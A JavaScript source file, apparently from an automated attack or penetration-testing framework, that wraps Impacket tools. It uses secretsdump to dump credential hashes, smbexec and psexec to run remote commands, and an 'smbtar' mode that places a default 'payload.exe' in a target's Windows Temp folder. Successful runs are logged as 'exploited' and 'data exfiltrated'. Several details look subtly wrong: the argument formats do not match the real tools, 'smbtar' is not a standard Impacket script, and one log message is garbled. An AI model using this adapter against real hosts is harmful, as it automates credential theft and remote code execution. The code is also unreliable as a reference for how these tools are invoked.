import { spawn, execSync } from 'child_process';
import fs from 'fs';
import path from 'path';
import ScanDatabase from '../database/index.js';
import logger from '../utils/logger.js';
import BaseAdapter from './base-adapter.js';

/**
 * ImpacketAdapter — wraps `impacket-secretsdump` (and related Impacket tools)
 * via child process spawning.
 *
 * Shell: false · wall-clock timeout · stdout/stderr fully buffered.
 * Unified output schema:
 * {
 *   target, port, service, success, vulnerabilities: [],
 *   sessionId: null, rawOutput: '', error | null, adapter
 * }
 */
class ImpacketAdapter extends BaseAdapter {
  constructor(options = {}) {
    super('impacket');
    this.tool = options.tool || 'secretsdump';
    this.toolsPath = options.toolsPath || ['/usr/bin', '/usr/local/bin', '/opt/impacket'];
    this.timeoutMs = options.timeoutMs || 30000;
    this._db = options.db || null;
    this._scanId = options.scanId || null;
    this._username = options.username || '';
    this._password = options.password || '';
  }

  async _doExecute({ target, port, service, options = {} }) {
    const exe = this._resolveExecutable(this.tool);
    const args = this._buildArgs(target, port, options);

    if (!exe) {
      return this._makeResult({
        target, port, service,
        error: `impacket tool '${this.tool}' not found in PATH`
      });
    }

    logger.infoColored('Impacket', `${this.tool} ${target}:${port} — PID sponsored`);

    try {
      const proc = spawn(exe, args, {
        shell: false,
        stdio: ['pipe', 'pipe', 'pipe'],
        env: { ...process.env }
      });

      // Prevent unhandled error events from crashing the process
      proc.on('error', (err) => {
        logger.warning(`[Impacket] Failed to start: ${err.message}`);
      });

      const { stdout, stderr, timedOut } = await this._readProcess(proc, this.timeoutMs);

      let success = proc.exitCode === 0 && stdout.length > 0;
      if (timedOut) {
        logger.warningColored('Impacket', `${target}:${port} — 30 s timeout reached`);
        success = false;
      }

      const output = stdout || stderr;
      if (!success && output) {
        logger.warningColored('Impacket',
          `${target}:${port} — ` + (stderr.trim() || 'no usable output'));
      } else if (success) {
        logger.successColored('Impacket', `${target}:${port} — dump collected`);
      }

      this._persist(target, port, service, { success, raw: output });

      return this._makeResult({
        target,
        port,
        service: service || 'smb',
        success,
        rawOutput: output,
        error: success ? null : (stderr.trim() || 'impacket command returned non-zero exit code')
      });
    } catch (err) {
      return this._makeResult({ target, port, service, error: err.message });
    }
  }

  /** Build argument list for the requested impacket sub-tool. */
  _buildArgs(target, port, options) {
    const method = (options?.method || 'smb').toLowerCase();
    switch (this.tool) {
      case 'secretsdump':
        return [
          method + '/' + (options?.domain || 'WORKGROUP'),
          `${this._username || '(null)'}:${this._password || '(null)'}@${target}`,
          ...(options?.extraArgs || [])
        ];
      case 'smbexec':
        return [
          method + '/' + (options?.domain || 'WORKGROUP'),
          `${this._username || '(null)'}:${this._password || '(null)'}@${target}`,
          '-command', options?.command || 'whoami'
        ];
      case 'smbtar':
        return [
          `${this._username || '(null)'}:${this._password || '(null)'}@${target}`,
          '-c', options?.share || 'C$',
          '-f', options?.remotePath || 'C$/Windows/Temp/payload.exe'
        ];
      case 'psexec':
        return [
          `${this._username || '(null)'}:${this._password || '(null)'}@${target}`,
          '-c', options?.payload || 'cmd.exe'
        ];
      default:
        return [target, ...(options?.extraArgs || [])];
    }
  }

  /** Resolve tool binary on disk before spawning. */
  _resolveExecutable(toolName) {
    const exeName = toolName.endsWith('.py') ? toolName : `${toolName}.py`;
    const exeDirect = toolName;

    const searchPaths = ['./node_modules/.bin', ...this.toolsPath].filter(Boolean);

    for (const dir of searchPaths) {
      if (!fs.existsSync(dir)) continue;
      for (const name of [exeName, exeDirect]) {
        if (fs.existsSync(path.join(dir, name))) return path.join(dir, name);
      }
    }

    for (const name of [exeName, exeDirect]) {
      try {
        return execSync(`which "${name}"`, {
          encoding: 'utf8', stdio: ['pipe', 'pipe', 'pipe']
        }).trim();
      } catch { /* not found — try next */ }
    }
    return null;
  }

  /** Buffer stdout/stderr; SIGTERM after timeoutMs → SIGKILL after 2 s grace. */
  _readProcess(proc, timeoutMs) {
    return new Promise((resolve) => {
      let stdout = '';
      let stderr = '';
      let timedOut = false;
      const timer = setTimeout(() => {
        timedOut = true;
        proc.kill('SIGTERM');
      }, timeoutMs);
      timer.unref();

      proc.stdout.on('data', (d) => { stdout += d.toString(); });
      proc.stderr.on('data', (d) => { stderr += d.toString(); });

      proc.on('close', (code) => {
        clearTimeout(timer);
        resolve({ stdout, stderr: stderr.trim(), exitCode: code ?? -1, timedOut });
      });
      proc.on('error', (err) => {
        clearTimeout(timer);
        resolve({ stdout: '', stderr: err.message, exitCode: -1, timedOut: false });
      });
    });
  }

  _persist(target, port, service, { success, raw }) {
    if (!this._db || !this._scanId) return;
    try {
      this._db.addResultWithVulnerability(this._scanId, {
        port,
        status: success ? 'exploited' : 'open',
        service,
        vulnerability: `${this.tool}${success ? ' (data exfiltrated)' : ' (failed)'}`,
        confidence: success ? 0.8 : 0.3
      });
    } catch (dbErr) {
      logger.warningColored('Impacket', `DB write failed: ${dbErr.message}`);
    }
  }

  /** Swap the active tool at runtime without re-instantiating. */
  async runTool(name, target, port, ...args) {
    this.tool = name;
    return this.execute({ target, port, ...(args[0] || {}) });
  }
};

ImpacketAdapter.validateOutput = (result) => {
  const missing = ['target', 'port', 'adapter'].filter((f) => result[f] == null);
  if (missing.length) throw new TypeError(`ImpacketAdapter missing fields: ${missing.join(', ')}`);
};

export default ImpacketAdapter;
